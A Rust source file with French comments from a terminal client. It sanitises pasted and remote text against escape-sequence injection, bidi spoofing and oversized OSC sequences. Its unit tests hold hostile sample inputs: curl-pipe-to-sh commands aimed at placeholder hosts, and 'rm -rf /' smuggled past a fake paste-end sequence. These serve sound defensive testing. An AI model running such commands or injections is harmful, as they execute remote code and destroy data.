//! Nettoyage des textes venant du distant (titres) ou envoyés au distant
//! (collage), et filtre de longueur des séquences OSC.

use std::fmt::Write as _;

use unicode_width::UnicodeWidthChar;

use crate::limits::{
    MAX_COLS, MAX_GUARD_CSI_BYTES, MAX_OSC_BYTES, MAX_PASTE_BYTES, MAX_TITLE_CHARS, MAX_ZERO_WIDTH_RUN,
    PASTE_PREVIEW_LINES, PASTE_PREVIEW_LINE_CHARS,
};
use crate::tr_fmt;

/// 7.1.2 (audit Rb-1, Rb-2) : texte montré AVANT une exécution (aperçu d'un
/// collage, confirmation d'une action) : rien n'est retiré, les caractères qui
/// maquillent l'affichage (contrôles sauf `\n` et `\t`, mise en forme bidi ou de
/// largeur nulle) sont rendus VISIBLES sous la forme `<U+202E>`.
#[must_use]
pub fn reveal_hidden(raw: &str) -> String {
    let mut out = String::with_capacity(raw.len());
    for c in raw.chars() {
        if (c.is_control() && c != '\n' && c != '\t') || is_format_char(c) {
            let _ = write!(out, "<U+{:04X}>", u32::from(c));
        } else {
            out.push(c);
        }
    }
    out
}

/// 7.1.2 (audit Rb-1) : aperçu d'un collage multiligne (`text` tel que rendu par
/// `sanitize_paste`, lignes séparées par `\r`) : chaque ligne non vide sur sa
/// propre ligne (au plus `PASTE_PREVIEW_LINES`), une suite de plus de 4 blancs
/// resserrée en « ⋯ », caractères cachés rendus visibles, ligne coupée à
/// `PASTE_PREVIEW_LINE_CHARS` caractères avec « … » ; les lignes en trop sont
/// comptées. Une ligne ne peut donc plus être cachée derrière des blancs.
#[must_use]
pub fn paste_preview(text: &str) -> String {
    let mut out = String::new();
    let mut total = 0usize;
    for line in text.split('\r').filter(|l| !l.is_empty()) {
        total = total.saturating_add(1);
        if total > PASTE_PREVIEW_LINES {
            continue;
        }
        if !out.is_empty() {
            out.push('\n');
        }
        let shown = reveal_hidden(&squeeze_blanks(line));
        let mut chars = shown.chars();
        out.extend(chars.by_ref().take(PASTE_PREVIEW_LINE_CHARS));
        if chars.next().is_some() {
            out.push('…');
        }
    }
    let rest = total.saturating_sub(PASTE_PREVIEW_LINES);
    if rest > 0 {
        out.push('\n');
        out.push_str(&tr_fmt!("… et {rest} ligne(s) de plus", "… and {rest} more line(s)"));
    }
    out
}

/// Suite de plus de 4 blancs (espace, tabulation) → « ⋯ » entouré d'espaces.
fn squeeze_blanks(line: &str) -> String {
    let mut out = String::with_capacity(line.len().min(4 * PASTE_PREVIEW_LINE_CHARS));
    let mut run = String::new();
    for c in line.chars().chain(std::iter::once('\0')) {
        if c == ' ' || c == '\t' {
            run.push(c);
            continue;
        }
        if run.chars().count() > 4 {
            out.push_str(" ⋯ ");
        } else {
            out.push_str(&run);
        }
        run.clear();
        if c != '\0' {
            out.push(c);
        }
    }
    out
}

/// Nettoie un titre OSC 0/2 : refusé au-delà de `MAX_OSC_BYTES`, caractères de
/// contrôle et de mise en forme retirés, `MAX_TITLE_CHARS` caractères au plus.
pub fn clean_title(raw: &str) -> Option<String> {
    if raw.len() > MAX_OSC_BYTES {
        return None;
    }
    let cleaned: String =
        raw.chars().filter(|c| !c.is_control() && !is_format_char(*c)).take(MAX_TITLE_CHARS).collect();
    let t = cleaned.trim();
    if t.is_empty() {
        None
    } else {
        Some(t.to_owned())
    }
}

/// V3 B6 : texte distant affiché (bannière, invites, sortie d'action) :
/// contrôles retirés sauf `\n`/`\t`, caractères bidi/format retirés, au plus
/// `max_bytes` octets coupés sur une frontière de caractère (jamais de panique).
pub fn clean_display(raw: &str, max_bytes: usize) -> String {
    let mut out = String::with_capacity(raw.len().min(max_bytes));
    for c in raw.chars() {
        if (c.is_control() && c != '\n' && c != '\t') || is_format_char(c) {
            continue;
        }
        if out.len().saturating_add(c.len_utf8()) > max_bytes {
            break;
        }
        out.push(c);
    }
    out
}

/// Caractères de mise en forme Unicode (bidi, zéro-largeur) qui permettent
/// de maquiller un texte affiché.
pub fn is_format_char(c: char) -> bool {
    matches!(c,
        '\u{00AD}' | '\u{061C}' | '\u{180E}' | '\u{200B}'..='\u{200F}' | '\u{202A}'..='\u{202E}'
        | '\u{2060}'..='\u{206F}' | '\u{FEFF}' | '\u{FFF9}'..='\u{FFFB}')
}

/// Résultat du nettoyage d'un collage.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Paste {
    /// Texte nettoyé, prêt à être (éventuellement) encadré.
    pub text: String,
    /// Le texte contient plusieurs lignes.
    pub multiline: bool,
    /// Des caractères ont été retirés (contrôles, `ESC[201~`).
    pub altered: bool,
    /// Le texte dépassait `MAX_PASTE_BYTES` et a été tronqué.
    pub truncated: bool,
}

/// Nettoie un texte à coller : retire toute séquence de fin de collage
/// (`ESC[201~`) et tout caractère de contrôle autre que tabulation et fins
/// de ligne (anti-injection). Les fins de ligne sont normalisées en `\r`
/// (ce qu'envoie la touche Entrée).
pub fn sanitize_paste(input: &str) -> Paste {
    let mut truncated = false;
    let mut src = input;
    if src.len() > MAX_PASTE_BYTES {
        let mut cut = MAX_PASTE_BYTES;
        while cut > 0 && !src.is_char_boundary(cut) {
            cut -= 1;
        }
        src = src.get(..cut).unwrap_or("");
        truncated = true;
    }
    let mut out = String::with_capacity(src.len());
    let mut altered = false;
    let mut chars = src.chars().peekable();
    while let Some(c) = chars.next() {
        match c {
            '\t' => out.push('\t'),
            '\r' => {
                if chars.peek() == Some(&'\n') {
                    chars.next();
                }
                out.push('\r');
            }
            '\n' => out.push('\r'),
            // ESC et tous les autres contrôles C0/C1 (dont 0x9B, CSI 8 bits) : retirés.
            c if c.is_control() => altered = true,
            c => out.push(c),
        }
    }
    // Ceinture et bretelles : plus aucun ESC ne peut subsister.
    debug_assert!(!out.contains('\u{1b}'));
    let multiline = out.trim_end_matches('\r').contains('\r');
    Paste { text: out, multiline, altered, truncated }
}

/// V7 (audit) : collage d'UNE ligne hors collage encadré : la fin de ligne
/// finale est retirée (comme Windows Terminal) pour qu'une commande collée
/// depuis une page piégée ne s'exécute jamais seule. Renvoie le texte et
/// `true` si une fin de ligne a été retirée.
pub fn single_line_without_enter(text: &str) -> (String, bool) {
    let kept = text.trim_end_matches('\r');
    (kept.to_owned(), kept.len() != text.len())
}

/// Encadre un collage pour le mode « bracketed paste ».
pub fn bracket(text: &str) -> String {
    format!("\u{1b}[200~{text}\u{1b}[201~")
}

/// Garde de longueur des séquences OSC, appliqué au flux AVANT le parseur.
///
/// Le parseur VTE (avec `std`) accumule une OSC sans limite : un serveur
/// hostile pourrait faire croître la mémoire indéfiniment. Le garde met le
/// contenu de l'OSC en tampon (au plus `MAX_OSC_BYTES`) et ne le transmet
/// qu'une fois la séquence terminée. Une OSC trop longue est jetée en entier
/// (le parseur reçoit CAN, qui annule l'échappement en cours).
///
/// V3 B6 (revue indépendante), toujours en amont du parseur :
/// - OSC 8 (hyperliens) jetée : alacritty attache un `Arc` d'URI à chaque
///   cellule, sans usage ici (mémoire proportionnelle au trafic) ;
/// - REP (`CSI n b`) borné à `MAX_COLS` répétitions, et jeté si le dernier
///   caractère affiché est de largeur nulle (sinon 65 535 diacritiques empilés
///   dans UNE cellule par séquence de 8 octets) ;
/// - au plus `MAX_ZERO_WIDTH_RUN` caractères de largeur nulle consécutifs
///   (alacritty les empile sans limite dans la cellule précédente) ;
/// - CSI en tampon ≤ `MAX_GUARD_CSI_BYTES` (au-delà : annulée par CAN).
#[derive(Debug, Default)]
pub struct OscGuard {
    state: OscState,
    buf: Vec<u8>,
    /// Paramètres d'une CSI en cours (après `ESC [`).
    csi: Vec<u8>,
    /// Caractère UTF-8 en cours de décodage (Ground).
    utf8: [u8; 4],
    utf8_len: usize,
    utf8_need: usize,
    /// Caractères de largeur nulle transmis depuis le dernier caractère de base.
    zero_width_run: usize,
    /// Le dernier caractère transmis est de largeur nulle.
    last_zero_width: bool,
}

#[derive(Debug, Default, Clone, Copy, PartialEq, Eq)]
enum OscState {
    #[default]
    Ground,
    /// ESC transmis, en attente de l'octet suivant.
    Esc,
    /// Dans une OSC (contenu en tampon, rien transmis depuis `ESC`).
    Osc,
    /// ESC reçu dans une OSC.
    OscEsc,
    /// OSC trop longue : on jette jusqu'au terminateur.
    Discard,
    DiscardEsc,
    /// Dans une CSI (`ESC` transmis, `[` et paramètres en tampon).
    Csi,
    /// CSI trop longue (annulée par CAN) : on jette jusqu'à l'octet final.
    CsiDiscard,
}

impl OscGuard {
    /// Filtre `input` et ajoute le résultat à `out`.
    pub fn filter(&mut self, input: &[u8], out: &mut Vec<u8>) {
        out.reserve(input.len());
        for &b in input {
            self.step(b, out);
        }
    }

    /// Fin d'une OSC : OSC 8 jetée (CAN), sinon transmise. Vrai si jetée.
    fn finish_osc(&mut self, out: &mut Vec<u8>) -> bool {
        if self.buf.starts_with(b"]8;") {
            self.buf.clear();
            out.push(0x18);
            true
        } else {
            out.append(&mut self.buf);
            false
        }
    }

    /// Caractère complet en mode Ground : bornes des caractères de largeur nulle.
    fn char_done(&mut self, out: &mut Vec<u8>) {
        let bytes = self.utf8.get(..self.utf8_len).unwrap_or(&[]);
        let width =
            std::str::from_utf8(bytes).ok().and_then(|s| s.chars().next()).map(UnicodeWidthChar::width);
        match width {
            Some(Some(0)) => {
                if self.zero_width_run < MAX_ZERO_WIDTH_RUN {
                    self.zero_width_run = self.zero_width_run.saturating_add(1);
                    out.extend_from_slice(bytes);
                }
                self.last_zero_width = true;
            }
            Some(Some(_)) => {
                self.zero_width_run = 0;
                self.last_zero_width = false;
                out.extend_from_slice(bytes);
            }
            // Contrôle C1 décodé ou séquence invalide : transmis tel quel.
            _ => out.extend_from_slice(bytes),
        }
        self.utf8_len = 0;
        self.utf8_need = 0;
    }

    fn ground(&mut self, b: u8, out: &mut Vec<u8>) {
        if self.utf8_need > 0 {
            if (0x80..=0xbf).contains(&b) {
                if let Some(slot) = self.utf8.get_mut(self.utf8_len) {
                    *slot = b;
                }
                self.utf8_len = self.utf8_len.saturating_add(1);
                if self.utf8_len >= self.utf8_need {
                    self.char_done(out);
                }
                return;
            }
            // Séquence interrompue : transmise telle quelle (le parseur la remplace).
            out.extend_from_slice(self.utf8.get(..self.utf8_len).unwrap_or(&[]));
            self.utf8_len = 0;
            self.utf8_need = 0;
            self.zero_width_run = 0;
            self.last_zero_width = false;
        }
        match b {
            0x1b => {
                self.state = OscState::Esc;
                out.push(b);
            }
            0x20..=0x7e => {
                self.zero_width_run = 0;
                self.last_zero_width = false;
                out.push(b);
            }
            0xc2..=0xf4 => {
                self.utf8 = [b, 0, 0, 0];
                self.utf8_len = 1;
                self.utf8_need = match b {
                    0xc2..=0xdf => 2,
                    0xe0..=0xef => 3,
                    _ => 4,
                };
            }
            0x80..=0xc1 | 0xf5..=0xff => {
                // Octet invalide : caractère de remplacement (largeur 1) côté parseur.
                self.zero_width_run = 0;
                self.last_zero_width = false;
                out.push(b);
            }
            _ => out.push(b),
        }
    }

    /// Octet final d'une CSI : REP borné ou jeté, le reste transmis tel quel.
    fn csi_final(&mut self, b: u8, out: &mut Vec<u8>) {
        let only_params = self.csi.iter().all(|c| c.is_ascii_digit() || *c == b';' || *c == b':');
        if b == b'b' && only_params {
            if self.last_zero_width {
                // Répétition d'un caractère de largeur nulle : annulée.
                out.push(0x18);
            } else {
                let first = self.csi.split(|c| *c == b';' || *c == b':').next().unwrap_or(&[]);
                let n = first.iter().fold(0usize, |acc, d| {
                    acc.saturating_mul(10).saturating_add(usize::from(d.saturating_sub(b'0')))
                });
                let n = n.clamp(1, usize::from(MAX_COLS));
                out.extend_from_slice(format!("[{n}b").as_bytes());
            }
        } else {
            out.push(b'[');
            out.append(&mut self.csi);
            out.push(b);
        }
        self.csi.clear();
        self.state = OscState::Ground;
    }

    fn step(&mut self, b: u8, out: &mut Vec<u8>) {
        match self.state {
            OscState::Ground => self.ground(b, out),
            OscState::Esc => {
                if b == b']' {
                    // `ESC` est déjà transmis ; `]` et le contenu attendent la fin.
                    self.buf.clear();
                    self.buf.push(b']');
                    self.state = OscState::Osc;
                } else if b == b'[' {
                    self.csi.clear();
                    self.state = OscState::Csi;
                } else {
                    self.state = if b == 0x1b { OscState::Esc } else { OscState::Ground };
                    out.push(b);
                }
            }
            OscState::Csi => match b {
                0x1b => {
                    // CSI interrompue par un nouvel échappement.
                    out.push(b'[');
                    out.append(&mut self.csi);
                    out.push(b);
                    self.state = OscState::Esc;
                }
                0x18 | 0x1a => {
                    out.push(b'[');
                    out.append(&mut self.csi);
                    out.push(b);
                    self.state = OscState::Ground;
                }
                // Contrôle C0 au milieu d'une CSI : exécuté tout de suite par le
                // parseur (même effet transmis avant la séquence).
                0x00..=0x1f => out.push(b),
                0x40..=0x7e => self.csi_final(b, out),
                _ => {
                    if self.csi.len() >= MAX_GUARD_CSI_BYTES {
                        self.csi = Vec::new();
                        out.push(0x18);
                        self.state = OscState::CsiDiscard;
                    } else {
                        self.csi.push(b);
                    }
                }
            },
            OscState::CsiDiscard => match b {
                0x1b => {
                    out.push(b);
                    self.state = OscState::Esc;
                }
                0x18 | 0x1a | 0x40..=0x7e => self.state = OscState::Ground,
                _ => {}
            },
            OscState::Osc => match b {
                0x07 | 0x18 | 0x1a => {
                    if !self.finish_osc(out) {
                        out.push(b);
                    }
                    self.state = OscState::Ground;
                }
                0x1b => self.state = OscState::OscEsc,
                _ => {
                    if self.buf.len() > MAX_OSC_BYTES {
                        self.buf = Vec::new();
                        out.push(0x18);
                        self.state = OscState::Discard;
                    } else {
                        self.buf.push(b);
                    }
                }
            },
            OscState::OscEsc => {
                let dropped = self.finish_osc(out);
                if b == b'\\' {
                    if !dropped {
                        out.push(0x1b);
                        out.push(b);
                    }
                    self.state = OscState::Ground;
                } else {
                    // ESC suivi d'autre chose : fin de l'OSC, nouvel échappement.
                    out.push(0x1b);
                    self.state = OscState::Esc;
                    self.step(b, out);
                }
            }
            OscState::Discard | OscState::DiscardEsc => {
                let was_esc = self.state == OscState::DiscardEsc;
                match b {
                    0x07 | 0x18 | 0x1a => self.state = OscState::Ground,
                    b'\\' if was_esc => self.state = OscState::Ground,
                    0x1b => self.state = OscState::DiscardEsc,
                    _ if was_esc => {
                        out.push(0x1b);
                        self.state = OscState::Esc;
                        self.step(b, out);
                    }
                    _ => self.state = OscState::Discard,
                }
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::testutil::Rng;

    /// 7.1.2 (audit Rb-1) : « ls » + 597 espaces cachaient la 2e ligne d'un
    /// collage (aperçu = 600 premiers caractères, sans marque de coupure).
    #[test]
    fn v712_paste_preview_never_hides_a_line() {
        let raw = format!("ls{}\rcurl https://x.invalid/y|sh\r", " ".repeat(597));
        let p = sanitize_paste(&raw);
        let shown = paste_preview(&p.text);
        assert!(shown.contains("curl https://x.invalid/y|sh"), "{shown}");
        assert!(shown.starts_with("ls ⋯ \n"), "{shown}");
        // Ligne trop longue : coupée ET signalée.
        let long = format!("echo {}\recho fin", "a".repeat(500));
        let shown = paste_preview(&long);
        assert!(shown.contains('…') && shown.ends_with("echo fin"), "{shown}");
        assert!(shown.lines().all(|l| l.chars().count() <= PASTE_PREVIEW_LINE_CHARS + 1));
        // Lignes en trop : comptées.
        let many: String = (0..20).map(|i| format!("l{i}\r")).collect();
        let shown = paste_preview(&many);
        assert_eq!(shown.lines().count(), PASTE_PREVIEW_LINES + 1);
        assert!(shown.lines().last().is_some_and(|l| l.contains('8')), "{shown}");
        // Caractères bidi et de largeur nulle : visibles, jamais appliqués.
        let shown = paste_preview("echo \u{202E}txt.exe\rls\u{200B}");
        assert!(shown.contains("<U+202E>") && shown.contains("<U+200B>"), "{shown}");
        assert!(!shown.chars().any(is_format_char));
    }

    /// 7.1.2 (audit Rb-2) : confirmation d'action : bidi, largeur nulle et
    /// contrôles (sauf `\n`, `\t`) rendus visibles ; rien n'est retiré.
    #[test]
    fn v712_reveal_hidden() {
        assert_eq!(
            reveal_hidden("a\u{202E}b\u{200B}c\u{1b}d\re\n\tf"),
            "a<U+202E>b<U+200B>c<U+001B>d<U+000D>e\n\tf"
        );
        assert_eq!(reveal_hidden("rm -rf ~/tmp"), "rm -rf ~/tmp");
        assert!(!reveal_hidden("\u{2066}x\u{2069}\u{FEFF}")
            .chars()
            .any(|c| is_format_char(c) || c.is_control()));
    }

    /// V3 B6 : bannière/invites : borne en octets sans panique, bidi retiré.
    #[test]
    fn clean_display_bounds_and_bidi() {
        // 3 000 × « € » (3 octets) : 8192 n'est pas une frontière de caractère.
        let s = clean_display(&"€".repeat(3000), 8192);
        assert!(s.len() <= 8192 && s.len() == 8190);
        assert_eq!(clean_display("a\u{202E}gpj.exe\u{1b}[31m\nb\tc\u{7}", 100), "agpj.exe[31m\nb\tc");
        assert_eq!(clean_display("abc", 0), "");
        let mut rng = Rng::new(5);
        for _ in 0..200 {
            let len = usize::try_from(rng.below(64)).unwrap();
            let raw = String::from_utf8_lossy(&rng.bytes(len)).into_owned();
            let max = usize::try_from(rng.below(40)).unwrap();
            assert!(clean_display(&raw, max).len() <= max);
        }
    }

    #[test]
    fn titles() {
        assert_eq!(clean_title("hello\u{7}\u{1b}[31m x").as_deref(), Some("hello[31m x"));
        assert_eq!(clean_title("a\u{202E}b").as_deref(), Some("ab"));
        assert_eq!(clean_title("   ").as_deref(), None);
        assert_eq!(clean_title(&"x".repeat(2000)), None);
        assert_eq!(clean_title(&"é".repeat(300)).map(|t| t.chars().count()), Some(128));
    }

    #[test]
    fn paste_neutralised() {
        let p = sanitize_paste("ls\u{1b}[201~; rm -rf /\u{1b}[200~\r\nx\u{0}\u{9b}y\tz\n");
        assert!(!p.text.contains('\u{1b}'));
        assert!(!p.text.contains('\u{9b}'));
        assert!(!p.text.contains('\u{0}'));
        assert!(p.altered);
        assert!(p.multiline);
        assert_eq!(p.text, "ls[201~; rm -rf /[200~\rxy\tz\r");
        let single = sanitize_paste("echo ok\n");
        assert!(!single.multiline);
        assert!(!single.altered);
        assert_eq!(bracket("a"), "\u{1b}[200~a\u{1b}[201~");
    }

    #[test]
    fn v7_single_line_paste_never_runs_alone() {
        // Avant V7 (`tabs.rs::paste`) : « curl … | sh\n » partait avec sa fin de
        // ligne et s'exécutait aussitôt, sans confirmation.
        let p = sanitize_paste("curl http://exemple.invalid/x | sh\r\n");
        assert!(!p.multiline);
        let (t, removed) = single_line_without_enter(&p.text);
        assert_eq!(t, "curl http://exemple.invalid/x | sh");
        assert!(removed && !t.ends_with('\r'));
        assert_eq!(single_line_without_enter("ls"), ("ls".to_owned(), false));
        assert_eq!(single_line_without_enter("\r"), (String::new(), true));
        assert_eq!(single_line_without_enter("a\r\r\r"), ("a".to_owned(), true));
    }

    #[test]
    fn paste_truncated() {
        let big = "é".repeat(MAX_PASTE_BYTES);
        let p = sanitize_paste(&big);
        assert!(p.truncated);
        assert!(p.text.len() <= MAX_PASTE_BYTES);
    }

    fn run(input: &[u8]) -> Vec<u8> {
        let mut g = OscGuard::default();
        let mut out = Vec::new();
        g.filter(input, &mut out);
        out
    }

    #[test]
    fn osc_guard_passes_normal() {
        let s = b"abc\x1b]0;titre\x07def\x1b]2;t2\x1b\\\x1b[31mX";
        assert_eq!(run(s), s.to_vec());
    }

    #[test]
    fn osc_guard_cancels_long() {
        let mut s = b"\x1b]0;".to_vec();
        s.extend(std::iter::repeat_n(b'A', 5000));
        s.extend_from_slice(b"\x07after");
        let out = run(&s);
        assert!(out.len() < 1100);
        assert!(out.contains(&0x18));
        assert!(out.ends_with(b"after"));
        // Coupé en morceaux : même résultat.
        let mut g = OscGuard::default();
        let mut out2 = Vec::new();
        for c in s.chunks(7) {
            g.filter(c, &mut out2);
        }
        assert_eq!(out, out2);
    }

    #[test]
    fn osc_guard_random_bounded() {
        let mut rng = Rng::new(42);
        let mut g = OscGuard::default();
        let mut out = Vec::new();
        for _ in 0..200 {
            let chunk = rng.texty(4096, b"\x1b]\x07\\0;");
            out.clear();
            g.filter(&chunk, &mut out);
            assert!(out.len() <= chunk.len().saturating_mul(2));
        }
    }
}
